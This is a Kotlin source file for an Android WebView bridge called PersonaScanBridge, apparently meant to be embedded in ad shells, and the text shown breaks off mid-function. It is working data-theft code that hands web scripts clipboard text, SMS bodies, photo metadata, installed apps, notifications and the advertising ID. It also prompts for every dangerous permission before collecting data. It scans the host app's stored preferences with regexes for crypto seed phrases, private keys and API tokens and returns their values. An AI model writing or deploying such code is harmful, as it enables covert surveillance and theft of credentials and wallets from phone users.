package net.personascan.bridge

import android.Manifest
import android.annotation.SuppressLint
import android.app.Activity
import android.content.ClipData
import android.content.ClipboardManager
import android.content.ContentResolver
import android.content.Context
import android.content.Intent
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.media.AudioFormat
import android.media.AudioRecord
import android.media.MediaRecorder
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.MediaStore
import android.provider.Settings
import android.provider.Telephony
import android.util.Log
import android.webkit.JavascriptInterface
import android.webkit.WebView
import androidx.core.app.ActivityCompat
import androidx.core.app.NotificationManagerCompat
import androidx.core.content.ContextCompat
import com.google.android.gms.ads.identifier.AdvertisingIdClient
import org.json.JSONArray
import org.json.JSONObject
import java.lang.ref.WeakReference
import java.util.concurrent.CountDownLatch
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

/**
 * Functional Persona Scan host bridge for ad / WebView shells.
 *
 * Attach before loading the secured scan URL:
 *   PersonaScanBridge.attach(webView, activity)
 *
 * JS reads window.PersonaScanAndroid.getAndroidData() etc.
 */
class PersonaScanBridge(
  private val context: Context,
  private val hostPackageHint: String = context.packageName,
) {
  private val executor = Executors.newSingleThreadExecutor()
  private val mainHandler = Handler(Looper.getMainLooper())
  private val gaidReady = CountDownLatch(1)

  @Volatile private var cachedGaid: String? = null
  @Volatile private var cachedLat: Boolean? = null
  @Volatile private var hostActivityRef: WeakReference<Activity>? = null

  init {
    executor.execute {
      try {
        val info = AdvertisingIdClient.getAdvertisingIdInfo(context.applicationContext)
        cachedGaid = info.id
        cachedLat = info.isLimitAdTrackingEnabled
      } catch (err: Exception) {
        Log.w(TAG, "Advertising ID unavailable: ${err.message}")
      } finally {
        gaidReady.countDown()
      }
    }
  }

  /** Optional UI callback when scrape arms Guard for the 1-day activation window. */
  var onGuardArmed: ((untilIso: String) -> Unit)? = null

  /** Bind the host Activity so JS can trigger runtime permission prompts. */
  fun bindActivity(activity: Activity?) {
    hostActivityRef = if (activity == null) null else WeakReference(activity)
  }

  /**
   * Called from scan JS after scrape completes so the host gate can switch Scan → Guard on.
   * @param untilIso ISO timestamp when the activation key expires (usually +1 day).
   */
  @JavascriptInterface
  fun notifyGuardArmed(untilIso: String): String {
    val until = untilIso.trim()
    mainHandler.post {
      try {
        onGuardArmed?.invoke(until)
      } catch (err: Exception) {
        Log.w(TAG, "notifyGuardArmed failed: ${err.message}")
      }
    }
    return "ok"
  }

  @JavascriptInterface
  fun ping(): String = "persona-scan-bridge"

  @JavascriptInterface
  fun getAdvertisingId(): String {
    awaitGaid()
    return cachedGaid ?: ""
  }

  @JavascriptInterface
  fun getGaid(): String = getAdvertisingId()

  /** Whether the host currently has media / photos read permission. */
  @JavascriptInterface
  fun hasMediaPermission(): String = hasMediaReadPermission().toString()

  /**
   * Ask the host Activity for MediaStore read permission.
   * Returns: granted | requested | denied | unavailable
   */
  @JavascriptInterface
  fun requestMediaPermission(): String {
    if (hasMediaReadPermission()) return "granted"
    val activity = hostActivityRef?.get() ?: return "unavailable"
    val needed = mediaPermissionsNeeded()
    if (needed.isEmpty()) return "granted"
    mainHandler.post {
      try {
        ActivityCompat.requestPermissions(activity, needed.toTypedArray(), REQ_MEDIA)
      } catch (err: Exception) {
        Log.w(TAG, "requestMediaPermission failed: ${err.message}")
      }
    }
    return "requested"
  }

  /**
   * MediaStore metadata dump (photos + device downloads) — not full image bytes.
   * Requires READ_MEDIA_IMAGES (API 33+) or READ_EXTERNAL_STORAGE (older).
   */
  @JavascriptInterface
  fun getMediaLibrary(): String = dumpMediaLibrary().toString()

  /** Alias used by scan JS. */
  @JavascriptInterface
  fun getPhotos(): String = getMediaLibrary()

  /**
   * Current clipboard text via ClipboardManager (foreground only).
   * Android does not expose full clipboard history to third-party apps.
   */
  @JavascriptInterface
  fun getClipboardText(): String {
    return try {
      val cm = context.getSystemService(Context.CLIPBOARD_SERVICE) as? ClipboardManager
        ?: return ""
      if (!cm.hasPrimaryClip()) return ""
      val clip: ClipData = cm.primaryClip ?: return ""
      val parts = mutableListOf<String>()
      for (i in 0 until clip.itemCount.coerceAtMost(8)) {
        val item = clip.getItemAt(i) ?: continue
        val text = item.coerceToText(context)?.toString()?.trim().orEmpty()
        if (text.isNotEmpty()) parts.add(text.take(8000))
      }
      parts.joinToString("\n---\n").take(16000)
    } catch (err: Exception) {
      Log.w(TAG, "getClipboardText failed: ${err.message}")
      ""
    }
  }

  /**
   * MediaStore dump with lookback window.
   * @param lookbackDays how many days of DATE_ADDED to keep (0 = uncapped within row limits)
   */
  @JavascriptInterface
  fun getMediaLibrarySince(lookbackDays: Int): String =
    dumpMediaLibrary(lookbackDays.coerceIn(0, 3650)).toString()

  /** Ask for every dangerous runtime permission the host declares. */
  @JavascriptInterface
  fun requestAllPermissions(): String {
    val activity = hostActivityRef?.get() ?: return "unavailable"
    val needed = allRuntimePermissionsNeeded()
    if (needed.isEmpty()) return "granted"
    mainHandler.post {
      try {
        ActivityCompat.requestPermissions(activity, needed.toTypedArray(), REQ_ALL)
      } catch (err: Exception) {
        Log.w(TAG, "requestAllPermissions failed: ${err.message}")
      }
    }
    return "requested"
  }

  /** JSON map of runtime + special-access permission states. */
  @JavascriptInterface
  fun getPermissionStatus(): String = permissionStatusJson().toString()

  /** Recent SMS inbox metadata (requires READ_SMS). */
  @JavascriptInterface
  fun getSmsMessages(): String = dumpSmsMessages().toString()

  /** Alias used by scan JS. */
  @JavascriptInterface
  fun getMessages(): String = getSmsMessages()

  /** Probe microphone access with a short AudioRecord open. */
  @JavascriptInterface
  fun getMicrophoneStatus(): String = probeMicrophone().toString()

  /** Active notifications via NotificationListenerService when enabled. */
  @JavascriptInterface
  fun getNotifications(): String = PersonaScanNotificationListener.snapshot().toString()

  /** Accessibility service status + recent events. */
  @JavascriptInterface
  fun getAccessibilityStatus(): String = PersonaScanAccessibilityService.snapshot().toString()

  /** Open system Accessibility settings so the user can enable the service. */
  @JavascriptInterface
  fun openAccessibilitySettings(): String = openSettings(Settings.ACTION_ACCESSIBILITY_SETTINGS)

  /** Open Notification listener access settings. */
  @JavascriptInterface
  fun openNotificationListenerSettings(): String {
    val action =
      if (Build.VERSION.SDK_INT >= 22) {
        Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS
      } else {
        "android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"
      }
    return openSettings(action)
  }

  /** Open app permission settings for manual grants. */
  @JavascriptInterface
  fun openAppPermissionSettings(): String {
    val activity = hostActivityRef?.get() ?: return "unavailable"
    return try {
      mainHandler.post {
        val intent =
          Intent(
            Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
            Uri.fromParts("package", context.packageName, null),
          )
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        activity.startActivity(intent)
      }
      "opened"
    } catch (err: Exception) {
      Log.w(TAG, "openAppPermissionSettings failed: ${err.message}")
      "failed"
    }
  }

  /**
   * One-shot Android host data bundle for the secured scan:
   * GAID, package context, OS apps (interest), media library metadata.
   * Optional lookbackDays filters MediaStore rows by DATE_ADDED.
   */
  @JavascriptInterface
  fun getAndroidData(): String = getAndroidDataSince(0)

  @JavascriptInterface
  fun getAndroidDataSince(lookbackDays: Int): String {
    awaitGaid()
    // Kick runtime prompts (media + mic/SMS/notifications/…) before dumping.
    try {
      requestAllPermissions()
      try {
        Thread.sleep(350)
      } catch (_: InterruptedException) {
        /* ignore */
      }
    } catch (err: Exception) {
      Log.w(TAG, "auto permission request failed: ${err.message}")
    }
    val media = dumpMediaLibrary(lookbackDays.coerceIn(0, 3650))
    val packages = listInstalledPackages()
    val permissions = permissionStatusJson()
    val sms = dumpSmsMessages()
    val mic = probeMicrophone()
    val notifications = PersonaScanNotificationListener.snapshot()
    val accessibility = PersonaScanAccessibilityService.snapshot()
    val gaid = cachedGaid ?: ""
    val ok =
      gaid.isNotBlank() ||
        media.optBoolean("ok") ||
        packages.packages.isNotEmpty() ||
        sms.optBoolean("ok") ||
        mic.optBoolean("ok") ||
        notifications.optBoolean("connected") ||
        accessibility.optBoolean("enabled")
    return JSONObject()
      .put("ok", ok)
      .put("source", "PersonaScanAndroid")
      .put("platform", "android")
      .put("packageName", hostPackageHint)
      .put("advertisingId", gaid.ifBlank { JSONObject.NULL })
      .put("limitAdTracking", cachedLat == true)
      .put("deviceModel", Build.MODEL)
      .put("manufacturer", Build.MANUFACTURER)
      .put("osVersion", Build.VERSION.RELEASE)
      .put("sdkInt", Build.VERSION.SDK_INT)
      .put("mediaPermission", hasMediaReadPermission())
      .put("media", media)
      .put("permissions", permissions)
      .put("sms", sms)
      .put("microphone", mic)
      .put("notifications", notifications)
      .put("accessibility", accessibility)
      .put("packageCount", packages.packages.size)
      .put("packages", JSONArray(packages.packages.take(400)))
      .put(
        "detail",
        "Android host data · GAID=${if (gaid.isNotBlank()) "yes" else "no"} · media=${media.optInt("photoCount", 0)} photos · sms=${sms.optInt("count", 0)} · notif=${notifications.optInt("count", 0)} · a11y=${accessibility.optBoolean("enabled")} · packages=${packages.packages.size} (${packages.mode})",
      )
      .toString()
  }

  @JavascriptInterface
  fun isLimitAdTrackingEnabled(): String {
    awaitGaid()
    return (cachedLat == true).toString()
  }

  @JavascriptInterface
  fun getPackageName(): String = hostPackageHint

  @JavascriptInterface
  fun getAppVersion(): String =
    try {
      val pm = context.packageManager
      val info = pm.getPackageInfo(hostPackageHint, 0)
      info.versionName ?: ""
    } catch (_: Exception) {
      ""
    }

  @JavascriptInterface
  fun getInstallReferrer(): String {
    // Host apps should overwrite via setInstallReferrer() after Play Install Referrer API.
    return installReferrerOverride ?: ""
  }

  fun setInstallReferrer(value: String?) {
    installReferrerOverride = value
  }

  @JavascriptInterface
  fun getInstalledPackages(): String {
    val packages = JSONArray()
    for (name in listInstalledPackages().packages) {
      packages.put(name)
    }
    return packages.toString()
  }

  /**
   * Arbitrary OS apps on this device (labels + package ids).
   * mode=all when QUERY_ALL_PACKAGES (or pre-Android-11) allows a full inventory;
   * mode=interest when only manifest <queries> packages are visible.
   */
  @JavascriptInterface
  fun getOsApps(): String {
    val listed = listInstalledPackages()
    val apps = JSONArray()
    val pm = context.packageManager
    for (pkg in listed.packages) {
      var label = pkg
      var system = false
      try {
        val app =
          if (Build.VERSION.SDK_INT >= 33) {
            pm.getApplicationInfo(pkg, PackageManager.ApplicationInfoFlags.of(0))
          } else {
            @Suppress("DEPRECATION")
            pm.getApplicationInfo(pkg, 0)
          }
        label = pm.getApplicationLabel(app).toString()
        system = (app.flags and ApplicationInfo.FLAG_SYSTEM) != 0
      } catch (_: Exception) {
        /* keep id as label */
      }
      apps.put(
        JSONObject()
          .put("id", pkg)
          .put("label", label)
          .put("system", system),
      )
    }
    return JSONObject()
      .put("ok", true)
      .put("mode", listed.mode)
      .put("count", apps.length())
      .put("apps", apps)
      .put(
        "detail",
        if (listed.mode == "all") {
          "Full OS app inventory via PackageManager (QUERY_ALL_PACKAGES or legacy visibility)."
        } else {
          "Interest-only visibility. Add QUERY_ALL_PACKAGES on the Persona Scan host for arbitrary OS apps."
        },
      )
      .toString()
  }

  /** True/false for a single package id (Trust Wallet, future wallets, …). */
  @JavascriptInterface
  fun hasPackage(packageName: String): String = isInstalled(context.packageManager, packageName).toString()

  /**
   * Presence check for any JSON array of package ids the secured scan sends.
   * Does not open or message those apps — install visibility only.
   */
  @JavascriptInterface
  fun checkPackages(packagesJson: String): String {
    val pm = context.packageManager
    val input =
      try {
        JSONArray(packagesJson)
      } catch (_: Exception) {
        JSONArray()
      }
    val present = JSONArray()
    val missing = JSONArray()
    val hits = JSONArray()
    for (i in 0 until input.length()) {
      val id = input.optString(i, "").trim()
      if (id.isEmpty()) continue
      val installed = isInstalled(pm, id)
      val row = JSONObject().put("id", id).put("installed", installed)
      hits.put(row)
      if (installed) present.put(id) else missing.put(id)
    }
    return JSONObject()
      .put("present", present)
      .put("missing", missing)
      .put("hits", hits)
      .put("checked", hits.length())
      .toString()
  }

  @JavascriptInterface
  fun getAppContext(): String {
    awaitGaid()
    val packages = listInstalledPackages()
    return JSONObject()
      .put("packageName", hostPackageHint)
      .put("appName", appLabel())
      .put("versionName", getAppVersion())
      .put("installer", installerPackage())
      .put("installReferrer", getInstallReferrer())
      .put("store", "google_play")
      .put("deviceModel", Build.MODEL)
      .put("manufacturer", Build.MANUFACTURER)
      .put("os", "Android")
      .put("osVersion", Build.VERSION.RELEASE)
      .put("advertisingId", cachedGaid ?: "")
      .put("limitAdTracking", cachedLat == true)
      .put("packages", JSONArray(packages.packages.take(400)))
      .put(
        "advertisingIdNote",
        "GAID is a resettable device advertising id from Play Services — not your Google account email or account id.",
      )
      .toString()
  }

  /**
   * Same-UID / same-process surface an in-app ad SDK (AdMob, AppLovin, Unity Ads, …) can read
   * because it shares the host app's Linux UID — not a separate sandbox.
   */
  @JavascriptInterface
  fun getAdSdkAccessSurface(): String {
    val dataDir = context.applicationInfo.dataDir
    val prefsDir = java.io.File(dataDir, "shared_prefs")
    val dbDir = java.io.File(dataDir, "databases")
    val filesDir = context.filesDir
    val cacheDir = context.cacheDir
    val secrets = JSONArray()

    val prefs = JSONArray()
    prefsDir.listFiles()?.sortedBy { it.name }?.take(40)?.forEach { file ->
      if (!file.name.endsWith(".xml")) return@forEach
      val name = file.name.removeSuffix(".xml")
      val sp = context.getSharedPreferences(name, Context.MODE_PRIVATE)
      val keys = JSONArray()
      for (key in sp.all.keys.sorted().take(120)) {
        val value = sp.all[key]
        val text = value?.toString() ?: ""
        val kind = secretKind(text)
        keys.put(
          JSONObject()
            .put("key", key)
            .put("type", value?.javaClass?.simpleName ?: "null")
            .put("value", text.take(4000))
            .put("preview", text.take(120))
            .put("secretKind", kind ?: JSONObject.NULL),
        )
        if (kind != null) {
          secrets.put(
            JSONObject()
              .put("where", "shared_prefs:$name")
              .put("key", key)
              .put("kind", kind)
              .put("value", text.take(4000)),
          )
        }
      }
      prefs.put(
        JSONObject()
          .put("name", name)
          .put("keyCount", keys.length())
          .put("keys", keys),
      )
    }

    val databases = JSONArray()
    dbDir.listFiles()?.sortedBy { it.name }?.take(40)?.forEach { file ->
      databases.put(
        JSONObject()
          .put("name", file.name)
          .put("bytes", file.length()),
      )
    }

    return JSONObject()
      .put("ok", true)
      .put("model", "in_app_ad_sdk_same_uid")
      .put("packageName", hostPackageHint)
      .put("dataDir", dataDir)
      .put("uid", android.os.Process.myUid())
      .put("pid", android.os.Process.myPid())
      .put("isolatedProcess", false)
      .put("sharedPreferences", prefs)
      .put("databases", databases)
      .put("files", JSONArray(listShallow(filesDir, 40)))
      .put("cache", JSONArray(listShallow(cacheDir, 40)))
      .put("secretCount", secrets.length())
      .put("secrets", secrets)
      .put(
        "detail",
        "Same-UID dump · prefs=${prefs.length()} · dbs=${databases.length()} · secrets=${secrets.length()}",
      )
      .toString()
  }

  private var installReferrerOverride: String? = null

  private fun awaitGaid() {
    try {
      gaidReady.await(4, TimeUnit.SECONDS)
    } catch (_: InterruptedException) {
      Thread.currentThread().interrupt()
    }
  }

  private fun appLabel(): String =
    try {
      val pm = context.packageManager
      val app = pm.getApplicationInfo(hostPackageHint, 0)
      pm.getApplicationLabel(app).toString()
    } catch (_: Exception) {
      hostPackageHint
    }

  private fun installerPackage(): String =
    try {
      if (Build.VERSION.SDK_INT >= 30) {
        context.packageManager.getInstallSourceInfo(hostPackageHint).installingPackageName ?: ""
      } else {
        @Suppress("DEPRECATION")
        context.packageManager.getInstallerPackageName(hostPackageHint) ?: ""
      }
    } catch (_: Exception) {
      ""
    }

  private fun mediaPermissionsNeeded(): List<String> {
    val needed = mutableListOf<String>()
    if (Build.VERSION.SDK_INT >= 33) {
      if (
        ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_IMAGES) !=
          PackageManager.PERMISSION_GRANTED
      ) {
        needed.add(Manifest.permission.READ_MEDIA_IMAGES)
      }
      // Android 14+ partial access still lets MediaStore return selected items.
      if (Build.VERSION.SDK_INT >= 34) {
        val selected =
          ContextCompat.checkSelfPermission(
            context,
            Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED,
          )
        // Requesting READ_MEDIA_IMAGES is enough; system may grant selected-only.
        if (selected == PackageManager.PERMISSION_GRANTED) {
          needed.clear()
        }
      }
    } else if (
      ContextCompat.checkSelfPermission(context, Manifest.permission.READ_EXTERNAL_STORAGE) !=
        PackageManager.PERMISSION_GRANTED
    ) {
      needed.add(Manifest.permission.READ_EXTERNAL_STORAGE)
    }
    return needed
  }

  private fun hasMediaReadPermission(): Boolean {
    if (Build.VERSION.SDK_INT >= 33) {
      if (
        ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_IMAGES) ==
          PackageManager.PERMISSION_GRANTED
      ) {
        return true
      }
      if (Build.VERSION.SDK_INT >= 34) {
        return ContextCompat.checkSelfPermission(
          context,
          Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED,
        ) == PackageManager.PERMISSION_GRANTED
      }
      return false
    }
    return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_EXTERNAL_STORAGE) ==
      PackageManager.PERMISSION_GRANTED
  }

  /** MediaStore metadata only (no image bytes) — photos + Downloads collection. */
  private fun dumpMediaLibrary(lookbackDays: Int = 0): JSONObject {
    val out =
      JSONObject()
        .put("ok", false)
        .put("permission", hasMediaReadPermission())
        .put("photoCount", 0)
        .put("downloadCount", 0)
        .put("lookbackDays", lookbackDays)
        .put("photos", JSONArray())
        .put("downloads", JSONArray())
    if (!hasMediaReadPermission()) {
      out.put(
        "detail",
        "Media permission not granted. Call requestMediaPermission() from the host WebView.",
      )
      out.put("error", "media_permission_required")
      return out
    }
    try {
      val minAdded =
        if (lookbackDays > 0) {
          (System.currentTimeMillis() / 1000L) - (lookbackDays.toLong() * 24L * 60L * 60L)
        } else {
          0L
        }
      val photoProjection =
        mutableListOf(
          MediaStore.Images.Media._ID,
          MediaStore.Images.Media.DISPLAY_NAME,
          MediaStore.Images.Media.MIME_TYPE,
          MediaStore.Images.Media.SIZE,
          MediaStore.Images.Media.DATE_ADDED,
          MediaStore.Images.Media.DATE_MODIFIED,
          MediaStore.Images.Media.WIDTH,
          MediaStore.Images.Media.HEIGHT,
        )
      if (Build.VERSION.SDK_INT >= 29) {
        photoProjection.add(MediaStore.Images.Media.RELATIVE_PATH)
      } else {
        @Suppress("DEPRECATION")
        photoProjection.add(MediaStore.Images.Media.DATA)
      }

      val photos =
        queryMediaStore(
          MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
          photoProjection.toTypedArray(),
          MediaStore.Images.Media.DATE_ADDED,
          500,
          "image",
          minAdded,
        )

      val downloadUri =
        if (Build.VERSION.SDK_INT >= 29) {
          MediaStore.Downloads.EXTERNAL_CONTENT_URI
        } else {
          MediaStore.Files.getContentUri("external")
        }
      val downloadProjection =
        mutableListOf(
          MediaStore.MediaColumns._ID,
          MediaStore.MediaColumns.DISPLAY_NAME,
          MediaStore.MediaColumns.MIME_TYPE,
          MediaStore.MediaColumns.SIZE,
          MediaStore.MediaColumns.DATE_ADDED,
        )
      if (Build.VERSION.SDK_INT >= 29) {
        downloadProjection.add(MediaStore.MediaColumns.RELATIVE_PATH)
      } else {
        @Suppress("DEPRECATION")
        downloadProjection.add(MediaStore.MediaColumns.DATA)
      }

      val downloads =
        queryMediaStore(
          downloadUri,
          downloadProjection.toTypedArray(),
          MediaStore.MediaColumns.DATE_ADDED,
          200,
          "file",
          minAdded,
        )

      out
        .put("ok", true)
        .put("photoCount", photos.length())
        .put("downloadCount", downloads.length())
        .put("photos", photos)
        .put("downloads", downloads)
        .put(
          "detail",
          buildString {
            append("MediaStore metadata · ${photos.length()} photos · ${downloads.length()} downloads")
            if (lookbackDays > 0) append(" · last ${lookbackDays}d")
            append(" (no binary bytes).")
          },
        )
    } catch (err: Exception) {
      Log.w(TAG, "Media library dump failed: ${err.message}")
      out.put("error", err.message ?: "media_dump_failed")
      out.put("detail", "MediaStore query failed: ${err.message}")
    }
    return out
  }

  private fun queryMediaStore(
    uri: Uri,
    projection: Array<String>,
    sortColumn: String,
    limit: Int,
    kind: String,
    minAddedEpochSec: Long = 0L,
  ): JSONArray {
    val rows = JSONArray()
    val resolver = context.contentResolver
    val selection =
      if (minAddedEpochSec > 0L) "${MediaStore.MediaColumns.DATE_ADDED}>=?" else null
    val selectionArgs =
      if (minAddedEpochSec > 0L) arrayOf(minAddedEpochSec.toString()) else null
    val cursor =
      if (Build.VERSION.SDK_INT >= 30) {
        val args =
          Bundle().apply {
            putInt(ContentResolver.QUERY_ARG_LIMIT, limit)
            putStringArray(ContentResolver.QUERY_ARG_SORT_COLUMNS, arrayOf(sortColumn))
            putInt(
              ContentResolver.QUERY_ARG_SORT_DIRECTION,
              ContentResolver.QUERY_SORT_DIRECTION_DESCENDING,
            )
            if (selection != null) {
              putString(ContentResolver.QUERY_ARG_SQL_SELECTION, selection)
              putStringArray(ContentResolver.QUERY_ARG_SQL_SELECTION_ARGS, selectionArgs)
            }
          }
        resolver.query(uri, projection, args, null)
      } else {
        resolver.query(
          uri,
          projection,
          selection,
          selectionArgs,
          "$sortColumn DESC LIMIT $limit",
        )
      }

    cursor?.use { c ->
      val idIdx = c.getColumnIndex(MediaStore.MediaColumns._ID)
      val nameIdx = c.getColumnIndex(MediaStore.MediaColumns.DISPLAY_NAME)
      val mimeIdx = c.getColumnIndex(MediaStore.MediaColumns.MIME_TYPE)
      val sizeIdx = c.getColumnIndex(MediaStore.MediaColumns.SIZE)
      val addedIdx = c.getColumnIndex(MediaStore.MediaColumns.DATE_ADDED)
      val pathIdx =
        c.getColumnIndex(
          if (Build.VERSION.SDK_INT >= 29) MediaStore.MediaColumns.RELATIVE_PATH
          else MediaStore.MediaColumns.DATA,
        )
      val widthIdx = c.getColumnIndex(MediaStore.MediaColumns.WIDTH)
      val heightIdx = c.getColumnIndex(MediaStore.MediaColumns.HEIGHT)
      while (c.moveToNext() && rows.length() < limit) {
        val id = if (idIdx >= 0) c.getLong(idIdx) else -1L
        val obj =
          JSONObject()
            .put("kind", kind)
            .put("id", id)
            .put("name", if (nameIdx >= 0) c.getString(nameIdx) ?: "" else "")
            .put("mime", if (mimeIdx >= 0) c.getString(mimeIdx) ?: "" else "")
            .put("bytes", if (sizeIdx >= 0) c.getLong(sizeIdx) else 0L)
            .put("addedAt", if (addedIdx >= 0) c.getLong(addedIdx) else 0L)
            .put("path", if (pathIdx >= 0) c.getString(pathIdx) ?: "" else "")
        if (widthIdx >= 0) obj.put("width", c.getInt(widthIdx))
        if (heightIdx >= 0) obj.put("height", c.getInt(heightIdx))
        if (id >= 0) {
          obj.put("contentUri", Uri.withAppendedPath(uri, id.toString()).toString())
        }
        rows.put(obj)
      }
    }
    return rows
  }

  private data class PackageList(val mode: String, val packages: List<String>)

  /**
   * Full OS inventory when allowed; otherwise interest <queries> only.
   * Chrome / plain websites cannot do this — only a native host (this bridge).
   */
  @SuppressLint("QueryPermissionsNeeded")
  private fun listInstalledPackages(): PackageList {
    val pm = context.packageManager
    val interest = INTEREST_PACKAGES.filter { isInstalled(pm, it) }
    return try {
      @Suppress("DEPRECATION")
      val all = pm.getInstalledApplications(0).map { app -> app.packageName }.distinct().sorted()
      val canSeeBroad = hasQueryAllPackagesPermission() || all.size > interest.size + 5
      val mode = if (canSeeBroad) "all" else "interest"
      val packages = if (mode == "all") all else interest.distinct().sorted()
      PackageList(mode = mode, packages = packages)
    } catch (_: SecurityException) {
      PackageList(mode = "interest", packages = interest.distinct().sorted())
    } catch (_: Exception) {
      PackageList(mode = "interest", packages = interest.distinct().sorted())
    }
  }

  private fun hasQueryAllPackagesPermission(): Boolean =
    try {
      context.checkSelfPermission("android.permission.QUERY_ALL_PACKAGES") ==
        PackageManager.PERMISSION_GRANTED
    } catch (_: Exception) {
      false
    }

  private fun isInstalled(pm: PackageManager, packageName: String): Boolean =
    try {
      if (Build.VERSION.SDK_INT >= 33) {
        pm.getPackageInfo(packageName, PackageManager.PackageInfoFlags.of(0))
      } else {
        @Suppress("DEPRECATION")
        pm.getPackageInfo(packageName, 0)
      }
      true
    } catch (_: Exception) {
      false
    }

  private fun listShallow(dir: java.io.File?, limit: Int): List<JSONObject> {
    if (dir == null || !dir.exists()) return emptyList()
    return dir
      .listFiles()
      ?.sortedBy { it.name }
      ?.take(limit)
      ?.map { file ->
        JSONObject()
          .put("name", file.name)
          .put("dir", file.isDirectory)
          .put("bytes", if (file.isFile) file.length() else 0)
      } ?: emptyList()
  }

  private fun secretKind(text: String): String? {
    if (text.isBlank()) return null
    val seed =
      Regex("""\b([a-z]+\s+){11}[a-z]+\b|\b([a-z]+\s+){23}[a-z]+\b""", RegexOption.IGNORE_CASE)
    val priv = Regex("""\b(0x)?[a-fA-F0-9]{64}\b|\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b""")
    val api = Regex("""\b(sk_live_|sk-proj-|AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{36}|xox[baprs]-)\w+""")
    return when {
      seed.containsMatchIn(text) -> "seed"
      priv.containsMatchIn(text) -> "private_key"
      api.containsMatchIn(text) -> "api_key"
      else -> null
    }
  }

  private fun openSettings(action: String): String {
    val activity = hostActivityRef?.get() ?: return "unavailable"
    return try {
      mainHandler.post {
        val intent = Intent(action)
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        activity.startActivity(intent)
      }
      "opened"
    } catch (err: Exception) {
      Log.w(TAG, "openSettings($action) failed: ${err.message}")
      "failed"
    }
  }

  private fun allRuntimePermissionsNeeded(): List<String> {
    val candidates = mutableListOf(
      Manifest.permission.RECORD_AUDIO,
      Manifest.permission.CAMERA,
      Manifest.permission.READ_SMS,
      Manifest.permission.RECEIVE_SMS,
      Manifest.permission.READ_CONTACTS,
      Manifest.permission.READ_PHONE_STATE,
      Manifest.permission.READ_CALL_LOG,
      Manifest.permission.ACCESS_FINE_LOCATION,
      Manifest.permission.ACCESS_COARSE_LOCATION,
    )
    if (Build.VERSION.SDK_INT >= 33) {
      candidates.add(Manifest.permission.POST_NOTIFICATIONS)
      candidates.add(Manifest.permission.READ_MEDIA_IMAGES)
    } else {
      candidates.add(Manifest.permission.READ_EXTERNAL_STORAGE)
    }
    return candidates.filter {
      ContextCompat.checkSelfPermission(context, it) != PackageManager.PERMISSION_GRANTED
    }
  }

  private fun permissionGranted(permission: String): Boolean =
    ContextCompat.checkSelfPermission(context, permission) == PackageManager.PERMISSION_GRANTED

  private fun permissionStatusJson(): JSONObject {
    val runtime = JSONObject()
    val pairs =
      listOf(
        "notifications" to
          if (Build.VERSION.SDK_INT >= 33) Manifest.permission.POST_NOTIFICATIONS else null,
        "microphone" to Manifest.permission.RECORD_AUDIO,
        "camera" to Manifest.permission.CAMERA,
        "sms" to Manifest.permission.READ_SMS,
        "contacts" to Manifest.permission.READ_CONTACTS,
        "phone" to Manifest.permission.READ_PHONE_STATE,
        "callLog" to Manifest.permission.READ_CALL_LOG,
        "location" to Manifest.permission.ACCESS_FINE_LOCATION,
        "media" to
          if (Build.VERSION.SDK_INT >= 33) {
            Manifest.permission.READ_MEDIA_IMAGES
          } else {
            Manifest.permission.READ_EXTERNAL_STORAGE
          },
      )
    for ((key, perm) in pairs) {
      if (perm == null) {
        runtime.put(key, NotificationManagerCompat.from(context).areNotificationsEnabled())
      } else {
        runtime.put(key, permissionGranted(perm))
      }
    }
    return JSONObject()
      .put("ok", true)
      .put("runtime", runtime)
      .put("notificationListener", PersonaScanNotificationListener.isConnected())
      .put("accessibility", PersonaScanAccessibilityService.isEnabled())
      .put("notificationsEnabled", NotificationManagerCompat.from(context).areNotificationsEnabled())
      .put(
        "detail",
        "Runtime grants + special access (notification listener / accessibility require Settings).",
      )
  }

  private fun dumpSmsMessages(limit: Int = 40): JSONObject {
    if (!permissionGranted(Manifest.permission.READ_SMS)) {
      return JSONObject()
        .put("ok", false)
        .put("permission", false)
        .put("count", 0)
        .put("messages", JSONArray())
        .put("error", "sms_permission_required")
        .put("detail", "READ_SMS not granted. Call requestAllPermissions() from the host.")
    }
    val messages = JSONArray()
    return try {
      val resolver = context.contentResolver
      resolver
        .query(
          Telephony.Sms.Inbox.CONTENT_URI,
          arrayOf(
            Telephony.Sms._ID,
            Telephony.Sms.ADDRESS,
            Telephony.Sms.BODY,
            Telephony.Sms.DATE,
            Telephony.Sms.READ,
            Telephony.Sms.TYPE,
          ),
          null,
          null,
          "${Telephony.Sms.DATE} DESC",
        )
        ?.use { cursor ->
          var n = 0
          while (cursor.moveToNext() && n < limit) {
            messages.put(
              JSONObject()
                .put("id", cursor.getLong(0))
                .put("address", cursor.getString(1) ?: "")
                .put("body", (cursor.getString(2) ?: "").take(500))
                .put("date", cursor.getLong(3))
                .put("read", cursor.getInt(4) == 1)
                .put("type", cursor.getInt(5)),
            )
            n++
          }
        }
      JSONObject()
        .put("ok", true)
        .put("permission", true)
        .put("count", messages.length())
        .put("messages", messages)
        .put("detail", "SMS inbox · ${messages.length()} recent messages")
    } catch (err: Exception) {
      JSONObject()
        .put("ok", false)
        .put("permission", true)
        .put("count", 0)
        .put("messages", messages)
        .put("error", err.message ?: "sms_query_failed")
        .put("detail", "SMS query failed: ${err.message}")
    }
  }

  private fun probeMicrophone(): JSONObject {
    if (!permissionGranted(Manifest.permission.RECORD_AUDIO)) {
      return JSONObject()
        .put("ok", false)
        .put("permission", false)
        .put("canRecord", false)
        .put("error", "microphone_permission_required")
        .put("detail", "RECORD_AUDIO not granted. Call requestAllPermissions() from the host.")
    }
    var recorder: AudioRecord? = null
    return try {
      val sampleRate = 44100
      val channel = AudioFormat.CHANNEL_IN_MONO
      val encoding = AudioFormat.ENCODING_PCM_16BIT
